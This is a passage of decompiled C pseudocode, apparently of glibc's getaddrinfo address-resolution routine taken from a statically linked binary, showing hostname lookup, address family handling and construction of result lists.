  undefined8 uStack_a10;
  undefined8 local_a08;
  undefined8 uStack_a00;
  undefined1 local_9f8 [16];
  undefined4 local_9e8;
  int iStack_9e4;
  undefined4 uStack_9e0;
  undefined4 uStack_9dc;
  undefined4 local_9d8;
  undefined1 auStack_9d4 [12];
  undefined1 local_9c8 [16];
  undefined1 local_9b8 [16];
  long local_9a0;
  long local_998;
  undefined1 *local_968;
  undefined8 local_960;
  undefined1 local_958 [1024];
  undefined1 local_558 [8];
  uint local_550;
  undefined4 uStack_54c;
  ulong local_548 [128];
  undefined1 local_148 [264];
  long local_40;
  
  bVar47 = 0;
  local_40 = in_FS_OFFSET[5];
  local_a98 = 0;
  local_ab0 = param_1;
  if (param_1 == (ulong *)0x0) {
    if (param_2 != (char *)0x0) {
LAB_00460413:
      if (*param_2 == '*') {
        if (param_2[1] == '\0') goto LAB_004603ff;
        local_ab0 = (ulong *)0x0;
      }
LAB_00460138:
      if (param_3 == (uint *)0x0) {
        param_3 = (uint *)&DAT_00522080;
LAB_004603a0:
        local_a88 = 0;
        local_a90 = (undefined2 *)0x0;
        local_aa1 = '\0';
        local_aa2 = '\0';
        FUN_004aaa70(&local_aa2,&local_aa1,&local_a90,&local_a88);
        uVar17 = param_3[1];
        if (uVar17 != 0) {
          local_ad1 = local_aa2;
          if ((uVar17 != 2) && (local_ad1 = local_aa1, uVar17 != 10)) {
LAB_00460e0b:
            local_ad1 = '\x01';
            goto LAB_004601ac;
          }
          if (local_ad1 != '\0') goto LAB_004601ac;
          goto LAB_004603f3;
        }
        local_ad1 = local_aa1;
        if (local_aa2 == '\0') {
          if (local_aa1 == '\0') goto LAB_00460e0b;
          uVar15 = 10;
        }
        else {
          uVar15 = 2;
          if (local_aa1 != '\0') goto LAB_004601ac;
        }
        local_ad1 = '\x01';
        uStack_a20 = *(undefined8 *)(param_3 + 2);
        local_a28 = CONCAT44(uVar15,(uint)*(undefined8 *)param_3);
        local_a18 = *(undefined8 *)(param_3 + 4);
        uStack_a10 = *(undefined8 *)(param_3 + 6);
        puVar41 = param_3 + 8;
        puVar42 = param_3 + 10;
        param_3 = (uint *)&local_a28;
        local_a08 = *(undefined8 *)puVar41;
        uStack_a00 = *(undefined8 *)puVar42;
LAB_004601ac:
        if ((param_2 == (char *)0x0) || (*param_2 == '\0')) {
          uVar17 = param_3[2];
          puVar41 = &DAT_005220c0;
          local_968 = local_958;
          puVar34 = (undefined8 *)local_558;
          for (lVar27 = 0x14; lVar27 != 0; lVar27 = lVar27 + -1) {
            *puVar34 = 0;
            puVar34 = puVar34 + (ulong)bVar47 * -2 + 1;
          }
          uVar11 = param_3[3];
          local_960 = 0x400;
          uVar26 = uVar17 | uVar11;
          if (uVar26 == 0) {
LAB_00460daf:
            local_960 = 0x400;
            iVar12 = 0;
            do {
              cVar9 = *(char *)((long)puVar41 + 0x1d);
              puVar42 = puVar41;
              while (puVar41 = puVar42 + 5, cVar9 != '\0') {
                lVar27 = (long)iVar12 * 0x10;
                *(undefined8 *)(local_558 + lVar27) = *(undefined8 *)puVar41;
                (&local_550)[(long)iVar12 * 4] = uVar26;
                *(undefined1 *)((long)local_548 + lVar27 + -4) = 1;
                if (*(char *)((long)puVar42 + 0x32) == '\0') goto LAB_0046029e;
                iVar12 = iVar12 + 1;
                cVar9 = *(char *)((long)puVar42 + 0x31);
                puVar42 = puVar41;
              }
            } while (*(char *)((long)puVar42 + 0x32) != '\0');
          }
          else {
            ppcVar28 = (char **)0x0;
            if (uVar11 != 0) goto LAB_0046060c;
            puVar41 = &DAT_005220d4;
            if (uVar17 != 0) goto LAB_00460220;
LAB_0046026c:
            local_960 = 0x400;
            uVar26 = (uint)ppcVar28;
            if (*(long *)(param_3 + 2) == 0) {
              if (*(char *)((long)puVar41 + 0x1e) != '\0') goto LAB_00460daf;
            }
            else {
              local_558._0_4_ = *puVar41;
              if ((puVar41[2] & 2) == 0) {
                uVar11 = puVar41[1];
              }
              local_558._4_4_ = uVar11;
              local_550 = uVar26;
              uStack_54c = CONCAT31(uStack_54c._1_3_,1);
            }
          }
LAB_0046029e:
          local_ab8 = (ulong *)local_558;
          local_ad0 = local_958;
          cStack_a50 = '\0';
          cStack_a4f = '\0';
          uStack_a4e = 0;
          local_a68 = (ulong *******)local_9f8;
          uVar17 = *param_3;
          puStack_a60 = (ulong *)0x0;
          puStack_a58 = (ulong *)0x0;
          local_9f8 = (undefined1  [16])0x0;
          local_9e8 = 0;
          iStack_9e4 = 0;
          iVar12 = iStack_9e4;
          uStack_9e0 = 0;
          uVar15 = uStack_9e0;
          uStack_9dc = 0;
          uVar3 = uStack_9dc;
          local_9d8 = 0;
          uVar8 = local_9d8;
          auStack_9d4 = SUB1612((undefined1  [16])0x0,4);
          local_9c8 = (undefined1  [16])0x0;
          local_9b8 = (undefined1  [16])0x0;
          if (local_ab0 != (ulong *)0x0) {
            if ((uVar17 & 0x40) == 0) {
              bVar45 = false;
              local_ac8 = local_ab0;
            }
            else {
              iVar12 = FUN_004aa6a0(local_ab0,&local_a48);
              if (iVar12 != 0) goto LAB_00460d48;
              if (local_a68 == (ulong *******)0x0) {
                if (local_40 == in_FS_OFFSET[5]) {
                  FUN_004200d0("at != NULL","getaddrinfo.c",0x373,"text_to_binary_address");
                }
                goto LAB_00462167;
              }
              bVar45 = true;
              local_ac8 = local_a48;
            }
            pppppppuVar22 = local_a68;
            lVar27 = (long)local_a68 + 0x14;
            *(undefined1 (*) [16])((long)local_a68 + 0x14) = (undefined1  [16])0x0;
            iVar12 = FUN_0045c4a0(local_ac8,lVar27);
            if (iVar12 == 0) {
              lVar29 = thunk_FUN_0043ea70(local_ac8,0x25);
              if (lVar29 == 0) {
                iVar12 = FUN_004ab9f0(10,local_ac8,lVar27);
              }
              else {
                iVar12 = FUN_004abb20(10,local_ac8,lVar29 - (long)local_ac8);
              }
              if (iVar12 < 1) {
                local_a68 = (ulong *******)0x0;
                if ((*param_3 & 4) == 0) goto LAB_004613da;
              }
              else {
                uVar17 = param_3[1];
                if ((uVar17 == 0) || (uVar17 == 10)) {
                  uVar15 = 10;
                }
                else {
                  if ((((uVar17 != 2) || (*(int *)((long)pppppppuVar22 + 0x14) != 0)) ||
                      (*(int *)(pppppppuVar22 + 3) != 0)) ||
                     (*(int *)((long)pppppppuVar22 + 0x1c) != -0x10000)) goto LAB_00460e17;
                  *(undefined4 *)((long)pppppppuVar22 + 0x14) = *(undefined4 *)(pppppppuVar22 + 4);
                  uVar15 = 2;
                }
                *(undefined4 *)(pppppppuVar22 + 2) = uVar15;
                if ((lVar29 == 0) ||
                   (iVar12 = FUN_004aa990(lVar27,lVar29 + 1,(long)pppppppuVar22 + 0x24), iVar12 == 0
                   )) {
                  if ((*param_3 & 2) == 0) goto LAB_004613ca;
                  puVar19 = (ulong *)FUN_0043ec10(local_ac8);
                  if (puVar19 != (ulong *)0x0) goto LAB_004606fe;
                  local_a68 = (ulong *******)0x0;
LAB_004618bd:
                  uVar17 = 0;
                  iVar12 = 10;
                  goto LAB_004608b4;
                }
                local_a68 = (ulong *******)0x0;
              }
LAB_00461626:
              uVar17 = 0;
              iVar12 = 2;
              goto LAB_004608b4;
            }
            if ((param_3[1] & 0xfffffffd) == 0) {
              *(undefined4 *)(pppppppuVar22 + 2) = 2;
              uVar17 = *param_3;
            }
            else {
              if ((param_3[1] != 10) || (uVar17 = *param_3, (uVar17 & 8) == 0)) {
LAB_00460e17:
                local_a68 = (ulong *******)0x0;
                uVar17 = 0;
                iVar12 = 9;
                goto LAB_004608b4;
              }
              pppppppuVar22[2] = (ulong ******)0xa;
              pppppppuVar22[3] = (ulong ******)0xffff000000000000;
              *(undefined4 *)(pppppppuVar22 + 4) = *(undefined4 *)((long)pppppppuVar22 + 0x14);
            }
            if ((uVar17 & 2) != 0) {
              puVar19 = (ulong *)FUN_0043ec10(local_ac8);
              if (puVar19 == (ulong *)0x0) {
                iVar12 = 10;
                local_a68 = (ulong *******)0x0;
                uVar17 = 0;
                goto LAB_004608b4;
              }
LAB_004606fe:
              puStack_a60 = puVar19;
              if (local_a68 == (ulong *******)0x0) goto LAB_004613da;
              if ((*param_3 & 2) == 0) goto LAB_0046076d;
              puVar24 = puVar19;
              if ((*param_3 & 0x80) == 0) goto LAB_0046075d;
              goto LAB_0046072a;
            }
LAB_004613ca:
            if (local_a68 != (ulong *******)0x0) goto LAB_0046076d;
LAB_004613da:
            if ((param_3[1] == 2) && ((*param_3 & 2) == 0)) {
              lVar27 = *in_FS_OFFSET;
              do {
                iVar12 = FUN_004626d0(local_ac8,2,&local_a48,local_968,local_960,&local_a80,
                                      lVar27 + -0x14);
                if (iVar12 != 0x22) {
                  if (iVar12 != 0) {
LAB_00461a9b:
                    iVar12 = *(int *)((long)in_FS_OFFSET + -0x14);
                    uVar17 = 0;
                    if (iVar12 == -1) goto LAB_004621a0;
                    iVar12 = (iVar12 != 2) + 3 + (uint)(iVar12 != 2);
                    goto LAB_004608b4;
                  }
                  if (local_a80 == 0) {
                    iVar12 = 2;
                    if (*(int *)((long)in_FS_OFFSET + -0x14) != 4) goto LAB_004618e8;
                    uVar17 = 0;
                    iVar12 = 5;
                    goto LAB_004608b4;
                  }
                  cVar9 = FUN_0045e1e0(param_3,2);
                  if (cVar9 != '\0') {
                    cStack_a50 = '\x01';
                    if (local_a68 == (ulong *******)0x0) goto LAB_004613ec;
                    goto LAB_00461b12;
                  }
                  break;
                }
                if (*(int *)((long)in_FS_OFFSET + -0x14) != -1) goto LAB_00461a9b;
                cVar9 = FUN_004a01d0(&local_968);
              } while (cVar9 != '\0');
              goto LAB_004618bd;
            }
LAB_004613ec:
            if (DAT_00563980 < 1) {
              local_a68 = (ulong *******)0x0;
              if (DAT_00563980 == 0) goto LAB_00461bb5;
LAB_00461417:
              local_aa0 = 0;
              local_a9c = 0xffffffff;
              cVar9 = FUN_004b1460(5,&local_a80);
              lVar27 = FUN_004afe40();
              if (lVar27 == 0) {
                if ((int)in_FS_OFFSET[-3] != 0xc) goto LAB_004621c8;
LAB_004621fc:
                iVar12 = 10;
LAB_00462206:
                if (cStack_a50 != '\0') {
                  FUN_0043c9f0(local_a68);
                }
                FUN_0043c9f0(puStack_a60);
                FUN_0043c9f0(puStack_a58);
                uVar17 = 0;
                local_a68 = (ulong *******)0x0;
                puStack_a60 = (ulong *)0x0;
                puStack_a58 = (ulong *)0x0;
                cStack_a50 = '\0';
                cStack_a4f = '\0';
                uStack_a4e = 0;
                goto LAB_004608b4;
              }
              if (cVar9 == '\0') {
LAB_004621c8:
                FUN_004b0360();
                if (*(int *)((long)in_FS_OFFSET + -0x14) == -1) goto LAB_00462248;
              }
              else {
                uVar26 = 0xffffffff;
                uVar11 = 0xffffffff;
                bVar46 = false;
                uVar17 = 0;
                do {
                  if (cStack_a50 != '\0') {
                    FUN_0043c9f0(local_a68);
                  }
                  FUN_0043c9f0(puStack_a60);
                  FUN_0043c9f0(puStack_a58);
                  local_a68 = (ulong *******)0x0;
                  puStack_a60 = (ulong *)0x0;
                  puStack_a58 = (ulong *)0x0;
                  cStack_a50 = '\0';
                  cStack_a4f = '\0';
                  uStack_a4e = 0;
                  if (bVar46) {
                    *(undefined4 *)((long)in_FS_OFFSET + -0x14) = 0xffffffff;
                    *(undefined4 *)(in_FS_OFFSET + -3) = 0x10;
                    break;
                  }
                  local_aa0 = 0;
                  if ((param_3[1] == 0) &&
                     (pcVar23 = (code *)FUN_004b1b10(local_a80,"gethostbyname4_r"),
                     pcVar23 != (code *)0x0)) {
                    lVar29 = *in_FS_OFFSET;
                    while (uVar11 = (*pcVar23)(local_ac8,&local_a68,local_968,local_960,
                                               *in_FS_OFFSET + -0x18,lVar29 + -0x14,0),
                          local_a9c = uVar11, uVar11 != 1) {
                      local_a68 = (ulong *******)0x0;
                      iVar12 = *(int *)((long)in_FS_OFFSET + -0x14);
                      if (((uVar11 != 0xfffffffe) || ((int)in_FS_OFFSET[-3] != 0x22)) ||
                         (iVar12 != -1)) {
                        if (iVar12 == 2) {
                          local_aa0 = 0xfffffffd;
                        }
                        else {
                          local_aa0 = (uint)(iVar12 == 4);
                        }
                        goto LAB_004623e8;
                      }
                      cVar10 = FUN_004a01d0(&local_968);
                      if (cVar10 == '\0') goto LAB_00461f49;
                    }
                    local_aa0 = 1;
                    if (((*param_3 & 2) != 0) && (puStack_a60 == (ulong *)0x0)) {
                      puVar19 = (ulong *)FUN_0043ec10(local_a68[1]);
                      if (puVar19 == (ulong *)0x0) {
LAB_00461f49:
                        FUN_004b0360(lVar27);
                        goto LAB_004621fc;
                      }
                      puStack_a60 = puVar19;
                    }
                    pppppppuVar22 = local_a68;
                    pppppppuVar37 = (ulong *******)&local_a68;
                    cVar10 = '\0';
                    if (local_a68 != (ulong *******)0x0) {
                      do {
                        uVar17 = *(uint *)(pppppppuVar22 + 2);
                        uVar16 = param_3[1];
                        pppppppuVar6 = (ulong *******)*pppppppuVar22;
                        pppppppuVar36 = pppppppuVar22;
                        cVar38 = cVar9;
                        if (uVar17 == 2) {
                          if (uVar16 == 10) {
                            if ((*param_3 & 8) == 0) {
LAB_004624b8:
                              *pppppppuVar37 = (ulong ******)pppppppuVar6;
                              pppppppuVar36 = pppppppuVar37;
                              cVar38 = cVar10;
                            }
                            else {
                              pppppppuVar22[2] = (ulong ******)0xa;
                              *(undefined4 *)(pppppppuVar22 + 4) =
                                   *(undefined4 *)((long)pppppppuVar22 + 0x14);
                              pppppppuVar22[3] = (ulong ******)0xffff000000000000;
                            }
                          }
                          else if ((uVar16 != 0) && (uVar16 != 2)) goto LAB_004624b8;
                        }
                        else if (uVar16 != 0) {
                          if (uVar17 != uVar16) goto LAB_004624b8;
                          if (uVar17 == 10) {
                            cStack_a4f = '\x01';
                          }
                        }
                        pppppppuVar22 = pppppppuVar6;
                        pppppppuVar37 = pppppppuVar36;
                        cVar10 = cVar38;
                      } while (pppppppuVar6 != (ulong *******)0x0);
                      if (cVar38 != '\0') {
                        local_aa0 = 0;
                      }
                    }
LAB_004623e8:
                    bVar25 = (char)uVar11 * '\x02' + 4;
                    uVar17 = local_aa0;
                  }
                  else if ((((*param_3 & 2) == 0) ||
                           (lVar29 = FUN_004b1b10(local_a80,"gethostbyname3_r"), lVar29 == 0)) &&
                          (lVar29 = FUN_004b1b10(local_a80,"gethostbyname2_r"), lVar29 == 0)) {
                    bVar25 = 2;
                    local_a9c = 0xffffffff;
                    *(undefined4 *)((long)in_FS_OFFSET + -0x14) = 0xffffffff;
                    *(undefined4 *)(in_FS_OFFSET + -3) = 0x10;
                    uVar11 = 0xffffffff;
                  }
                  else {
                    uVar11 = param_3[1];
                    if ((uVar11 == 10) || (uVar11 == 0)) {
                      iVar12 = FUN_0045e5e0(lVar29,10,local_ac8);
                      if (iVar12 != 0) {
LAB_00462668:
                        FUN_004b0360(lVar27);
                        goto LAB_00462206;
                      }
                      uVar26 = local_a9c;
                      uVar17 = local_aa0;
                      if (((param_3[1] & 0xfffffffd) == 0) ||
                         (((param_3[1] == 10 && ((*param_3 & 8) != 0)) &&
                          (((*param_3 & 0x10) != 0 || (cStack_a4f == '\0')))))) goto LAB_0046207c;
                    }
                    else if ((uVar11 & 0xfffffffd) == 0) {
LAB_0046207c:
                      iVar12 = FUN_0045e5e0(lVar29,2,local_ac8,param_3,&local_968,&local_a68,
                                            &local_a9c,&local_aa0);
                      if (iVar12 != 0) goto LAB_00462668;
                      if (param_3[1] == 2) {
                        uVar26 = local_a9c;
                        uVar17 = local_aa0;
                      }
                    }
                    puVar19 = puStack_a58;
                    if ((uVar26 == 1) || (local_a9c == 1)) {
                      puVar24 = puStack_a60;
                      if (((*param_3 & 2) != 0) && (puStack_a60 == (ulong *)0x0)) {
                        pcVar23 = (code *)FUN_004b1b10(local_a80,"getcanonname_r");
                        local_a48 = local_ac8;
                        if (pcVar23 != (code *)0x0) {
                          if (puVar19 == (ulong *)0x0) {
                            puVar19 = local_ac8;
                          }
                          iVar12 = (*pcVar23)(puVar19,local_148,0x100,&local_a48,
                                              *in_FS_OFFSET + -0x18);
                          if (iVar12 != 1) {
                            local_a48 = local_ac8;
                          }
                        }
                        puVar24 = (ulong *)FUN_0043ec10(local_a48);
                        if (puVar24 == (ulong *)0x0) goto LAB_00461f49;
                      }
                      puStack_a60 = puVar24;
                      local_a9c = 1;
                      bVar25 = 6;
                      uVar11 = 1;
                    }
                    else if (uVar26 == 0xfffffffe) {
                      local_a9c = 0xfffffffe;
                      uVar11 = 0xfffffffe;
                      bVar25 = 0;
                    }
                    else {
                      uVar11 = local_a9c;
                      if (local_a9c == 0xffffffff) {
                        bVar25 = 2;
                        if (uVar26 != 0xffffffff) {
                          bVar25 = (char)uVar26 * '\x02' + 4;
                          uVar11 = uVar26;
                          local_a9c = uVar26;
                        }
                      }
                      else {
                        bVar25 = (char)local_a9c * '\x02' + 4;
                      }
                    }
                  }
                  uVar16 = *(uint *)(local_a80 + 8) >> (bVar25 & 0x1f) & 3;
                  if (uVar16 == 1) break;
                  bVar46 = uVar16 == 2;
                  lVar29 = local_a80 + 0x10;
                  plVar1 = (long *)(local_a80 + 0x10);
                  local_a80 = lVar29;
                } while (*plVar1 != 0);
                FUN_004b0360(lVar27);
                if ((0xfffffffd < uVar11) && (*(int *)((long)in_FS_OFFSET + -0x14) == -1)) {
LAB_00462248:
                  iVar12 = 0xb;
                  goto LAB_00462206;
                }
                if ((local_aa0 != 0) && (uVar17 != 0)) {
                  if ((local_aa0 == 0xfffffffd) && (uVar17 == 0xfffffffd)) {
                    iVar12 = 3;
                  }
                  else {
                    iVar12 = 5;
                  }
                  goto LAB_00462206;
                }
              }
              if (local_a68 == (ulong *******)0x0) goto LAB_00461626;
LAB_00461b12:
              if ((*param_3 & 2) != 0) {
                puVar19 = puStack_a60;
                if ((*param_3 & 0x80) != 0) {
                  puVar24 = puStack_a60;
                  if (puStack_a60 == (ulong *)0x0) {
                    puVar24 = local_ab0;
                    puVar19 = (ulong *)0x0;
                  }
                  goto LAB_0046072a;
                }
                goto LAB_0046074a;
              }
              goto LAB_0046076d;
            }
            DAT_00563980 = DAT_00563980 + 1;
            if (DAT_00563980 < 0x65) {
              local_a68 = (ulong *******)0x0;
              goto LAB_00461417;
            }
            DAT_00563980 = 0;
LAB_00461bb5:
            local_a68 = (ulong *******)0x0;
            if (DAT_00563fd5 != '\0') goto LAB_00461417;
            local_a48 = (ulong *)0x0;
            iVar12 = FUN_004639f0(local_ac8,&local_a48,*in_FS_OFFSET + -0x14);
            puVar19 = local_a48;
            if (local_a48 == (ulong *)0x0) {
              if (iVar12 == 0) goto LAB_00461626;
              if (DAT_00563980 == 0) {
                if (*(int *)((long)in_FS_OFFSET + -0x14) == -1) {
                  if ((int)in_FS_OFFSET[-3] == 0xc) goto LAB_004618bd;
                }
                else if (*(int *)((long)in_FS_OFFSET + -0x14) == 2) {
                  iVar12 = 3;
                  uVar17 = 0;
                  goto LAB_004608b4;
                }
LAB_004621a0:
                uVar17 = 0;
                iVar12 = 0xb;
                goto LAB_004608b4;
              }
LAB_00461e17:
              if (local_a68 == (ulong *******)0x0) goto LAB_00461417;
              goto LAB_00461b12;
            }
            iVar12 = (int)*local_a48;
            puVar33 = (undefined4 *)local_a48[3];
            pppppppuVar22 = (ulong *******)FUN_0043d690((long)iVar12,0x28);
            if (pppppppuVar22 == (ulong *******)0x0) {
LAB_004623b7:
              FUN_0043c9f0(puVar19);
              iVar12 = 10;
            }
            else {
              cStack_a50 = '\x01';
              if (iVar12 < 1) {
                puVar24 = puStack_a60;
                if ((((*param_3 & 2) != 0) && (puVar19[1] != 0)) &&
                   (puVar24 = (ulong *)FUN_0043ec10(), puVar19 = local_a48, puVar24 == (ulong *)0x0)
                   ) goto LAB_004623b7;
              }
              else {
                uVar39 = puVar19[2];
                lVar27 = 0;
                iVar18 = 0;
                do {
                  uVar11 = (uint)*(byte *)(uVar39 + lVar27);
                  uVar17 = param_3[1];
                  if (*(byte *)(uVar39 + lVar27) == 2) {
                    if (uVar17 == 10) {
                      if ((*param_3 & 8) != 0) {
                        lVar29 = 4;
                        pppppppuVar37 = pppppppuVar22 + (long)iVar18 * 5;
                        *(undefined4 *)(pppppppuVar37 + 2) = 10;
                        uVar15 = *puVar33;
                        *(undefined4 *)((long)pppppppuVar37 + 0x1c) = 0xffff0000;
                        *(undefined4 *)(pppppppuVar37 + 4) = uVar15;
                        goto LAB_00461cac;
                      }
                    }
                    else {
                      uVar11 = 2;
                      lVar29 = 4;
                      if ((uVar17 & 0xfffffffd) == 0) goto LAB_00461c91;
                    }
                    lVar29 = 4;
                  }
                  else if ((uVar17 == 0) || (uVar11 == uVar17)) {
                    lVar29 = 0x10;
LAB_00461c91:
                    pppppppuVar37 = pppppppuVar22 + (long)iVar18 * 5;
                    if ((uVar17 == 0) || (uVar11 == uVar17)) {
                      *(uint *)(pppppppuVar37 + 2) = uVar11;
                      FUN_0045c2a0((long)pppppppuVar37 + 0x14,puVar33);
                      uVar39 = puVar19[2];
                      if (*(char *)(uVar39 + lVar27) == '\n') {
                        cStack_a4f = '\x01';
                      }
                      iVar12 = (int)*puVar19;
                    }
LAB_00461cac:
                    lVar44 = (long)iVar18;
                    iVar18 = iVar18 + 1;
                    *pppppppuVar37 = (ulong ******)(pppppppuVar22 + lVar44 * 5 + 5);
                  }
                  else {
                    lVar29 = 0x10;
                  }
                  puVar33 = (undefined4 *)((long)puVar33 + lVar29);
                  lVar27 = lVar27 + 1;
                } while ((int)lVar27 < iVar12);
                puVar24 = puStack_a60;
                if ((((*param_3 & 2) != 0) && (puVar19[1] != 0)) &&
                   (puVar24 = (ulong *)FUN_0043ec10(), puVar19 = local_a48, puVar24 == (ulong *)0x0)
                   ) goto LAB_004623b7;
                puStack_a60 = puVar24;
                puVar24 = puStack_a60;
                if (iVar18 != 0) {
                  pppppppuVar22[(long)iVar18 * 5 + -5] = (ulong ******)0x0;
                  local_a68 = pppppppuVar22;
                  FUN_0043c9f0(puVar19);
                  goto LAB_00461e17;
                }
              }
              puStack_a60 = puVar24;
              FUN_0043c9f0(puVar19);
              iVar12 = 2;
            }
            FUN_0043c9f0(pppppppuVar22);
            cStack_a50 = '\0';
            if (!bVar45) {
              FUN_0043c9f0(puStack_a60);
              FUN_0043c9f0(puStack_a58);
              if (local_968 != local_ad0) {
                FUN_0043c9f0();
              }
              iVar12 = -iVar12;
              goto LAB_00460d56;
            }
            uVar17 = 0;
            goto LAB_00461306;
          }
          uVar11 = param_3[1];
          iStack_9e4 = (int)_DAT_005195d0;
          uStack_9e0 = (undefined4)((ulong)_DAT_005195d0 >> 0x20);
          uStack_9dc = (undefined4)_UNK_005195d8;
          local_9d8 = (undefined4)((ulong)_UNK_005195d8 >> 0x20);
          if (uVar11 == 0) {
            pppppppuVar22 = (ulong *******)(auStack_9d4 + 4);
            local_9e8 = 10;
            local_9f8._8_8_ = 0;
            local_9f8._0_8_ = pppppppuVar22;
            if ((uVar17 & 1) == 0) {
              local_9c8._0_12_ = ZEXT412(2) << 0x40;
              local_9c8._12_4_ = 0;
LAB_004616ac:
              *(undefined4 *)((long)pppppppuVar22 + 0x14) = 0x100007f;
            }
            else {
              local_9c8._0_12_ = ZEXT412(2) << 0x40;
              local_9c8._12_4_ = 0;
              iStack_9e4 = iVar12;
              uStack_9e0 = uVar15;
              uStack_9dc = uVar3;
              local_9d8 = uVar8;
            }
LAB_004616b3:
            uVar17 = *param_3;
            iVar12 = iStack_9e4;
            uVar15 = uStack_9e0;
            uVar3 = uStack_9dc;
            uVar8 = local_9d8;
          }
          else if (uVar11 == 10) {
            local_9e8 = 10;
            if ((uVar17 & 1) == 0) {
              iVar12 = iStack_9e4;
              uVar15 = uStack_9e0;
              uVar3 = uStack_9dc;
              uVar8 = local_9d8;
            }
          }
          else if (uVar11 == 2) {
            local_9e8 = 2;
            pppppppuVar22 = (ulong *******)local_9f8;
            iStack_9e4 = iVar12;
            uStack_9e0 = uVar15;
            uStack_9dc = uVar3;
            local_9d8 = uVar8;
            if ((uVar17 & 1) == 0) goto LAB_004616ac;
            goto LAB_004616b3;
          }
          local_9d8 = uVar8;
          uStack_9dc = uVar3;
          uStack_9e0 = uVar15;
          iStack_9e4 = iVar12;
          if ((uVar17 & 2) == 0) {
            bVar45 = false;
            puStack_a60 = (ulong *)0x0;
            local_ac8 = (ulong *)0x0;
LAB_0046076d:
            uVar17 = 0;
            puVar19 = &local_a98;
            pppppppuVar22 = local_a68;
            do {
              uVar15 = *(undefined4 *)(pppppppuVar22 + 2);
              puVar24 = local_ab8;
              cVar9 = (char)uStack_54c;
              if ((short)uVar15 == 10) {
                if ((((cStack_a4f == '\0') || ((*param_3 & 0x18) != 8)) ||
                    (*(int *)((long)pppppppuVar22 + 0x14) != 0)) ||
                   ((*(int *)(pppppppuVar22 + 3) != 0 ||
                    (*(int *)((long)pppppppuVar22 + 0x1c) != -0x10000)))) {
                  while (cVar9 != '\0') {
                    puVar20 = (ulong *)FUN_0043c4b0(0x4c);
                    *puVar19 = (ulong)puVar20;
                    if (puVar20 == (ulong *)0x0) goto LAB_00461a6e;
                    uVar11 = *param_3;
                    uVar30 = puVar24[1];
                    uVar39 = *puVar24;
                    *(undefined2 *)(puVar20 + 6) = 10;
                    puVar19 = puVar20 + 5;
                    *(short *)((long)puVar20 + 0x32) = (short)(int)uVar30;
                    *(undefined4 *)((long)puVar20 + 0x34) = 0;
                    *puVar20 = CONCAT44(uVar15,uVar11) & 0xffffffffffff;
                    puVar20[1] = uVar39;
                    *(undefined4 *)(puVar20 + 2) = 0x1c;
                    puVar20[3] = (ulong)(puVar20 + 6);
                    puVar20[4] = (ulong)puStack_a60;
                    puStack_a60 = (ulong *)0x0;
                    puVar20[5] = 0;
                    uVar39 = *(ulong *)((long)pppppppuVar22 + 0x1c);
                    puVar20[7] = *(ulong *)((long)pppppppuVar22 + 0x14);
                    puVar20[8] = uVar39;
                    *(undefined4 *)(puVar20 + 9) = *(undefined4 *)((long)pppppppuVar22 + 0x24);
                    pcVar31 = (char *)((long)puVar24 + 0x1c);
                    puVar24 = puVar24 + 2;
                    cVar9 = *pcVar31;
                  }
                  goto LAB_00460897;
                }
              }
              else {
                while (cVar9 != '\0') {
                  puVar21 = (ulong *)FUN_0043c4b0(0x40);
                  *puVar19 = (ulong)puVar21;
                  puVar20 = puStack_a60;
                  if (puVar21 == (ulong *)0x0) goto LAB_00461a6e;
                  uVar11 = *param_3;
                  uVar39 = puVar24[1];
                  uVar30 = *puVar24;
                  *(short *)(puVar21 + 6) = (short)uVar15;
                  puVar19 = puVar21 + 5;
                  uVar3 = *(undefined4 *)((long)puVar24 + 4);
                  *(short *)((long)puVar21 + 0x32) = (short)(int)uVar39;
                  *(undefined4 *)(puVar21 + 2) = 0x10;
                  puVar21[5] = 0;
                  *puVar21 = CONCAT44(uVar15,uVar11) & 0xffffffffffff;
                  puVar21[1] = CONCAT44(uVar3,(int)uVar30);
                  puStack_a60 = (ulong *)0x0;
                  puVar21[3] = (ulong)(puVar21 + 6);
                  puVar21[4] = (ulong)puVar20;
                  uVar3 = *(undefined4 *)((long)pppppppuVar22 + 0x14);
                  puVar21[7] = 0;
                  *(undefined4 *)((long)puVar21 + 0x34) = uVar3;
                  pcVar31 = (char *)((long)puVar24 + 0x1c);
                  puVar24 = puVar24 + 2;
                  cVar9 = *pcVar31;
                }
LAB_00460897:
                uVar17 = uVar17 + 1;
              }
              pppppppuVar22 = (ulong *******)*pppppppuVar22;
            } while (pppppppuVar22 != (ulong *******)0x0);
LAB_004608aa:
            iVar12 = 0;
            goto LAB_004608b4;
          }
          if ((uVar17 & 0x80) != 0) {
            local_ac8 = (ulong *)0x0;
            puVar24 = (ulong *)0x0;
            bVar45 = false;
            puVar19 = (ulong *)0x0;
LAB_0046072a:
            iVar12 = FUN_004aa7c0(puVar24,&local_a48);
            if (iVar12 == 0) {
              FUN_0043c9f0(puVar19);
              puVar19 = local_a48;
            }
            else {
              if (iVar12 != -0x69) {
                iVar12 = -iVar12;
LAB_004618e8:
                uVar17 = 0;
                goto LAB_004608b4;
              }
LAB_0046074a:
              if ((puVar19 == (ulong *)0x0) &&
                 (puVar19 = (ulong *)FUN_0043ec10(local_ab0), puVar19 == (ulong *)0x0))
              goto LAB_004618bd;
            }
LAB_0046075d:
            puStack_a60 = puVar19;
            if (local_a68 != (ulong *******)0x0) goto LAB_0046076d;
            uVar17 = 0;
            goto LAB_004608aa;
          }
          puVar19 = (ulong *)FUN_0043ec10(0);
          if (puVar19 != (ulong *)0x0) {
            local_ac8 = (ulong *)0x0;
            bVar45 = false;
            goto LAB_0046075d;
          }
          iVar12 = 10;
          uVar17 = 0;
          goto joined_r0x00461319;
        }
        local_a78 = param_2;
        local_a70 = FUN_0048eb30(param_2,&local_a48,10);
        if ((char)*local_a48 != '\0') {
          if ((*param_3 & 0x400) != 0) goto LAB_004603f3;
          local_a70 = -1;
        }
        uVar17 = param_3[2];
        local_968 = local_958;
        puVar34 = (undefined8 *)local_558;
        for (lVar27 = 0x14; lVar27 != 0; lVar27 = lVar27 + -1) {
          *puVar34 = 0;
          puVar34 = puVar34 + (ulong)bVar47 * -2 + 1;
        }
        uVar11 = param_3[3];
        local_960 = 0x400;
        if (uVar11 == 0 && uVar17 == 0) {
          puVar41 = &DAT_005220c0;
          ppcVar28 = &local_a78;
          uVar11 = 0;
          iVar12 = local_a70;
          if (-1 < local_a70) {
LAB_00460263:
            ppcVar28 = (char **)(ulong)(ushort)((ushort)iVar12 << 8 | (ushort)iVar12 >> 8);
            goto LAB_0046026c;
          }
LAB_004604d7:
          local_960 = 0x400;
          if (*(char *)((long)puVar41 + 0x1e) != '\0') {
